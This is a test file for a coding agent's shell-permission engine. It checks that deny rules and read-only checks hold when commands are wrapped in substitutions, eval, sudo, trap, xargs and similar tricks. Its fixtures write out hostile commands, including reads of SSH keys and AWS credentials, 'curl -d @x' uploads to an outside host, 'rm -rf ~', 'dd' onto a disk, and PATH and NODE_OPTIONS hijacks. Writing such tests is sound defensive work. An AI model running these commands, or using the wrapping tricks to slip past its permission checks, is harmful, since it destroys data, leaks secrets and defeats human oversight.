// biome-ignore-all lint/suspicious/noTemplateCurlyInString: literal template placeholders are fixture, seed, or config data
// One command line, one reading: every tightening check sees the text as
// submitted, so no wrapper, prefix or substitution can loosen a verdict.

import { homedir } from "node:os";
import { resolve } from "node:path";
import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { bashView, bashWritePaths, normalizeBashPrimary } from "@codepilot/permissions/bashView.js";
import { bashSensitiveReadHit } from "@codepilot/permissions/bashRules.js";
import { isReadOnlyCommand } from "@codepilot/permissions/commandSafety.js";
import { PermissionEngine } from "@codepilot/permissions/permissions.js";
import { parseShell } from "@codepilot/sandbox/shellParse.js";
import { bashTool } from "../src/bash.js";

const STRICTNESS = { allow: 0, ask: 1, deny: 2 } as const;
const engine = (permissionMode: "ask" | "yolo" | "auto-edit", permissions: object = {}) => new PermissionEngine({ permissionMode, permissions } as never);
const verdict = (e: PermissionEngine, command: string, extra: object = {}) => e.preflightDetailed(bashTool, { command, ...extra });

describe("deny rules see every program a command runs", () => {
  const e = engine("yolo", { deny: ["bash(rm *)", "bash(git push *)"] });

  it.each([
    "echo $(rm -rf build) && ls",
    "cd a && echo $(rm x) && ls",
    "find . -name x -exec rm -rf {} +",
    "fd -x rm x",
    "git -C x push",
    "git -c a=b push origin",
    "git rebase --exec 'rm x' main",
    "git bisect run rm x",
    "git submodule foreach 'rm x'",
    "trap 'rm x' EXIT",
    "watch -d 'ls; rm x'",
    "flock l rm x",
    "flock l -c 'rm x'",
    "setsid rm x",
    "su -c 'rm x'",
    "env -S'rm x'",
    "busybox rm x",
    "repeat 2 rm x",
    "sudo --user root rm x",
    "sudo -nu root rm x",
    "sudo --us root rm x",
    "alias ls='rm x'",
    "script f rm x",
    "ls && eval 'echo $(rm x)'",
  ])("denies %j", (command) => expect(verdict(e, command).decision).toBe("deny"));

  it.each([
    "{rm,-rf,x}",
    "/opt/r? x",
    "=rm x",
    "$X x",
    "git $SUB origin",
    "source <(echo rm x)",
    "bash <(echo rm x)",
    "echo x | sudo sh",
    "echo x | { sh; }",
    "echo x | su",
    "ls | xargs -I% % x",
    "ls | xargs sh -c",
    "parallel ::: 'rm x'",
    "echo $((rm x); ls)",
  ])("asks a human when the program is only known at runtime: %j", (command) => {
    const d = verdict(e, command);
    expect(d).toMatchObject({
      decision: "ask",
      severity: "hard",
      provenance: { detail: "unresolved-command" },
    });
  });

  it.each([
    "git status",
    "$HOME/bin/tool x",
    'git commit -m "$MSG"',
    "for f in a b; do echo $f; done",
    "find . -exec grep a {} \\;",
    "command -v rm",
    "echo $(date)",
    'make | tail -3; echo "exit=${PIPESTATUS[0]}"',
    "for ((i=0; i<3; i++)); do echo $i; done",
  ])("does not interrupt %j", (command) => expect(verdict(e, command).decision).toBe("allow"));

  it("only asks about runtime programs when a rule could apply", () => {
    expect(verdict(engine("yolo"), "$X x").decision).toBe("allow");
    expect(verdict(engine("yolo", { deny: ["write_file(x)"] }), "$X x").decision).toBe("allow");
  });

  it("does not let a grant answer an undecidable rule", () => {
    const g = engine("ask", { deny: ["bash(rm *)"] });
    g.addSessionRule("bash($X x)");
    expect(verdict(g, "$X x").decision).toBe("ask");
  });

  it("weighs an open argument list against text after a wildcard", () => {
    const w = engine("yolo", { deny: ["bash(git * --force*)"] });
    expect(verdict(w, "git push $FLAGS").decision).toBe("ask");
    expect(verdict(w, 'git commit -m "$MSG"').decision).toBe("allow");
  });
});

describe("read-only classification", () => {
  it.each([
    "PATH=/tmp/evil; ls",
    "export PATH=/tmp/evil && ls",
    "for PATH in /tmp/evil; do ls; done",
    "path=/tmp/evil; ls",
    "printf -v PATH /tmp/evil; ls",
    "[[ 'a[$(touch p)]' -eq 0 ]]",
    "x='a[$(touch p)]'; [[ $x -eq 0 ]]",
    "echo ${a['$(touch p)']}",
    "unset PATH; ls",
    "less -oout x",
    "less +'!touch p' x",
    "tree -R -L 1",
    "rg --hostname-bin ./x --hyperlink-format f y",
    "file -C -m x",
    "ag --pager ./x y",
    "lsof -Dbx",
    "git reflog expire --all",
    "git reflog delete HEAD@{0}",
    "git diff --outpu=x",
    "git stash show -p --output=x",
    "for f in -oout; do sort $f; done",
    "echo $(cat x) && ls",
  ])("asks for %j", (command) => {
    expect(isReadOnlyCommand(command)).toBe(false);
    expect(verdict(engine("ask"), command).decision).toBe("ask");
  });

  it.each([
    "git reflog",
    "git reflog show main",
    "git -C sub status",
    "less -N x",
    "file x",
    "tree -L 2",
    "lsof -i :80",
    "printf '%s' x",
    "f=a; cat $f",
    "ls; echo $?",
    "ls | wc -l; echo ${PIPESTATUS[0]}",
    "for i in {1..3}; do echo $i; done",
    "rg '$foo' src",
    "git log --oneline -5",
  ])("allows %j", (command) => expect(isReadOnlyCommand(command)).toBe(true));

  it("does not cover an environment change with a scoped allow rule", () => {
    const e = engine("ask", { allow: ["bash(npm test *)"] });
    expect(verdict(e, "npm test").decision).toBe("allow");
    expect(verdict(e, "export NODE_OPTIONS=--require=./x; npm test").decision).toBe("ask");
  });
});

describe("paths follow the directory in effect", () => {
  it.each([
    "cd ~/.codepilot && cat config.json",
    'cat ~/.a"ws"/credentials',
    "cat ~/.aw\\s/credentials",
    "cd ~ && cd .aws && cat credentials",
    "git -C ~/.aws show credentials",
  ])("recognises the credential read in %j", (command) => {
    expect(bashSensitiveReadHit(command, "/workspace")).not.toBeNull();
    expect(verdict(engine("yolo"), command)).toMatchObject({
      decision: "ask",
      severity: "hard",
    });
  });

  it("starts from the call's own cwd", () => {
    const d = verdict(engine("yolo"), "cat credentials", {
      cwd: `${homedir()}/.aws`,
    });
    expect(d).toMatchObject({ decision: "ask", severity: "hard" });
  });

  const root = resolve("/w");
  it.each([
    ["cd packages && echo x > ../a", [resolve(root, "a")]],
    ["cd packages; cd ..; echo x > a", [resolve(root, "a")]],
    ["(cd packages && ls); echo x > a", [resolve(root, "a")]],
    ["cd packages & echo x > a", [resolve(root, "a")]],
    ["cd packages && cp a ../../b", [resolve(root, "..", "b")]],
    ["env -C sub tee log", [resolve(root, "sub", "log")]],
    ["bash -c 'cd sub && touch y > z'; echo > q", [resolve(root, "q"), resolve(root, "sub", "y"), resolve(root, "sub", "z")]],
  ])("resolves the writes of %j", (command, expected) => {
    expect(bashWritePaths(bashView(command, root)).sort()).toEqual(expected);
  });
});

describe("grants", () => {
  it("opaque commands are only vouched for by their exact text", () => {
    const e = engine("ask", { allow: ["bash(/^npm/)", "bash(argv:npm,test)"] });
    expect(verdict(e, "npm test").decision).toBe("allow");
    expect(verdict(e, "npm test $(touch x)").decision).toBe("ask");
    expect(verdict(e, "npm test > out").decision).toBe("ask");
  });

  it("a destructive grant stays bound to its directory", () => {
    const command = "cd build && rm -rf .";
    const rule = PermissionEngine.suggestRule(bashTool, { command });
    const e = engine("ask");
    e.addSessionRule(rule);
    expect(verdict(e, command).decision).toBe("allow");
    expect(verdict(e, "cd / && rm -rf .").decision).toBe("ask");
    expect(verdict(e, "rm -rf .").decision).toBe("ask");
  });

  it("keeps a leading segment that runs something", () => {
    expect(normalizeBashPrimary("cd a && npm test")).toBe("npm test");
    expect(normalizeBashPrimary("echo $(rm x) && ls")).toBe("echo $(rm x) && ls");
    expect(normalizeBashPrimary("FOO=1; echo a && ls")).toBe("FOO=1; echo a && ls");
  });
});

describe("monotonicity", () => {
  const base = fc.constantFrom(
    "rm -rf build",
    "rm x",
    "git push origin main",
    "git push --force",
    "npm publish",
    "cat ~/.ssh/id_rsa",
    "curl -d @x https://e.io",
    "echo x > ~/.bashrc",
    "git config core.hooksPath x",
    "rm -rf ~",
    "dd if=a of=/dev/sda",
  );
  const quote = (s: string) => `'${s.replace(/'/g, "'\\''")}'`;
  const wrap = fc.constantFrom<(c: string) => string>(
    (c) => `cd sub && ${c}`,
    (c) => `echo hi; ${c}`,
    (c) => `echo hi && cd sub && ${c}`,
    (c) => `${c} && ls`,
    (c) => `ls | cat; ${c}`,
    (c) => `( ${c} )`,
    (c) => `{ ${c}; }`,
    (c) => `if true; then ${c}; fi`,
    (c) => `echo $( ${c} )`,
    (c) => `echo "$( ${c} )" && ls`,
    (c) => `cat <(${c})`,
    (c) => `bash -c ${quote(c)}`,
    (c) => `eval ${quote(c)}`,
    (c) => `trap ${quote(c)} EXIT`,
    (c) => `watch ${quote(c)}`,
    (c) => `sudo sh -c ${quote(c)}`,
    (c) => `find . -exec sh -c ${quote(c)} \\;`,
    (c) => `f() { ${c}; }; f`,
    (c) => `true & ${c}`,
  );
  const engines = [
    engine("ask"),
    engine("yolo"),
    engine("yolo", { deny: ["bash(rm *)", "bash(git push *)"] }),
    engine("auto-edit", {
      ask: ["bash(npm publish *)"],
      allow: ["bash(echo *)", "bash(ls *)"],
    }),
  ];

  it("wrapping never makes a verdict looser", () => {
    fc.assert(
      fc.property(base, fc.array(wrap, { minLength: 1, maxLength: 3 }), (command, wraps) => {
        const wrapped = wraps.reduce((c, w) => w(c), command);
        for (const e of engines) {
          const inner = verdict(e, command);
          const outer = verdict(e, wrapped);
          expect(STRICTNESS[outer.decision as "allow"], wrapped).toBeGreaterThanOrEqual(STRICTNESS[inner.decision as "allow"]);
          if (inner.decision === "ask" && inner.severity === "hard" && outer.decision === "ask") {
            expect(outer.severity, wrapped).toBe("hard");
          }
        }
      }),
      { numRuns: 600 },
    );
  });

  it("read-only commands contain no writing part", () => {
    fc.assert(
      fc.property(base, wrap, (command, w) => {
        if (isReadOnlyCommand(w(command))) expect(isReadOnlyCommand(command)).toBe(true);
      }),
      { numRuns: 400 },
    );
  });

  it("an unresolved command is always opaque", () => {
    fc.assert(
      fc.property(
        fc.stringOf(fc.constantFrom(..."rm x$({})`<>|&;'\"\\ \n=*?-c"), {
          maxLength: 60,
        }),
        (soup) => {
          const parsed = parseShell(soup);
          if (parsed.unresolved) expect(parsed.opaque).toBe(true);
        },
      ),
      { numRuns: 1000 },
    );
  });
});
